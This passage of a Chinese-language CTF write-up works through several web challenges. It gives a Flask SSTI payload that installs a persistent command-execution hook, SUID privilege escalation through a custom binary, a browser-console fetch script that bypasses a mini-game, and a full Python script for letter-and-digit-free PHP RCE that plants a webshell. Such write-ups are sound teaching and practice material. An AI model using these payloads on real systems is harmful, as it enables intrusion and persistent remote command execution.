{{url_for.__globals__['__builtins__']['eval']("app.after_request_funcs.setdefault(None, []).append(lambda resp: CmdResp if request.args.get('cmd') and exec(\"global CmdResp;CmdResp=__import__(\'flask\').make_response(__import__(\'os\').popen(request.args.get(\'cmd\')).read())\")==None else resp)",{'request':url_for.__globals__['request'],'app':url_for.__globals__['sys'].modules['__main__'].__dict__['app']})}}
```

然后get传参cmd即可getshell

访问flag发现无内容，ls -l 发现为root可读，考虑提权。

采取suid提权，使用rev指令发现无反应。

用base64读取rev文件内容，然后再解码，丢进ida，得到如下代码：

```
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int i; // [rsp+1Ch] [rbp-4h]

  for ( i = 1; argc > i + 1; ++i )
  {
    if ( !strcmp("--HDdss", argv[i]) )
      execvp(argv[i + 1], (char *const *)&argv[i + 1]);
  }
  return 0;
}
```

接下来就显而易见了，payload:`rev --HDdss tac /flag`

得到flag。

### 摸金偶遇FLAG，拼尽全力难战胜

审计代码，发现是js写的小游戏，payload如下:

```
// 获取挑战数据并验证
fetch('/get_challenge?count=9')
  .then(response => response.json())
  .then(data => {
    const numbers = data.numbers;
    const token = data.token;
    // 发送验证请求
    return fetch('/verify', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({ answers: numbers, token: token })
    });
  })
  .then(response => response.json())
  .then(data => {
    if (data.correct) {
      console.log('Flag:', data.flag);
    } else {
      console.log('Failed:', data.message);
    }
  })
  .catch(error => console.error('Error:', error));
```

直接打开f12，在控制台输入上面的代码即可获得flag

### 这是…Webshell？

打开后，页面给出源代码。

```
<?php
highlight_file(__FILE__);
if(isset($_GET['shell'])) {
    $shell = $_GET['shell'];
    if(!preg_match('/[A-Za-z0-9]/is', $_GET['shell'])) {
        eval($shell);
    } else {
        echo "Hacker!";
    }
}
?>
```

无数字字母rce，使用Wappalyzer查看php版本为5。参考[无字母数字webshell总结-先知社区](https://xz.aliyun.com/news/7702)。

脚本如下：

```
import requests
import time
from urllib.parse import urlencode

def check_success(url):
    """检查是否成功上传webshell"""
    try:
        test_data = {'shell': 'echo "WEBSHELL_TEST";'}
        response = requests.post(url, data=test_data, timeout=5)
        if 'WEBSHELL_TEST' in response.text:
            return True
    except:
        pass
    return False

def exploit_get_params_with_post_file():
    base_url = "http://127.0.0.1:53746/"
    shell_url = "http://127.0.0.1:53746/success.php"

    # GET参数
    get_params = {
        'shell': '''?><?=`. /???/????????[@-[]`?>'''
    }

    # 文件内容 - 通过POST上传
    file_content = '''echo '<?php
highlight_file(__FILE__);
eval($_POST[1]);?>' > success.php'''
    files = {
        'file': ('1.txt', file_content, 'text/plain')
    }

    # 构建带GET参数的URL
    target_url = f"{base_url}?{urlencode(get_params)}"

    print("开始尝试上传webshell...")
    print(f"目标URL: {target_url}")
    print(f"Webshell位置: {shell_url}")
    print("-" * 50)

    attempt = 1
    while True:
        try:
            print(f"尝试第 {attempt} 次...")

            # 发送POST请求（包含文件），URL中带有GET参数
            response = requests.post(
                target_url,
                files=files,
                timeout=10
            )

            print(f"请求状态码: {response.status_code}")
            print(f"响应长度: {len(response.text)} 字节")

            # 检查是否成功
            if check_success(shell_url):
                print("\n" + "=" * 60)
                print("✅ Webshell上传成功！")
                print(f"Webshell地址: {shell_url}")
                print("使用方法: POST方式发送 shell=你的命令")
                print("示例: curl -X POST -d \"shell=system('whoami');\" " + shell_url)
                print("=" * 60)
                break

            else:
                print("❌ 尚未成功，等待3秒后重试...")
                time.sleep(3)

        except requests.exceptions.ConnectionError:
            print("❌ 连接失败，检查服务是否启动")
            time.sleep(5)
        except requests.exceptions.Timeout:
            print("⏰ 请求超时，继续尝试...")
            time.sleep(3)
        except KeyboardInterrupt:
            print("\n用户中断操作")
            break
        except Exception as e:
            print(f"⚠️  发生错误: {e}")
            time.sleep(3)

        attempt += 1
        if attempt % 10 == 0:
            print("等待5秒继续...")
            time.sleep(5)

if __name__ == "__main__":
    exploit_get_params_with_post_file()
```

之后访问success.php就可以getshell了。

### 这是…Webshell?_revenge

payload跟**这是…Webshell?**一样。咱上题好像用的方法太狠了喵呜。
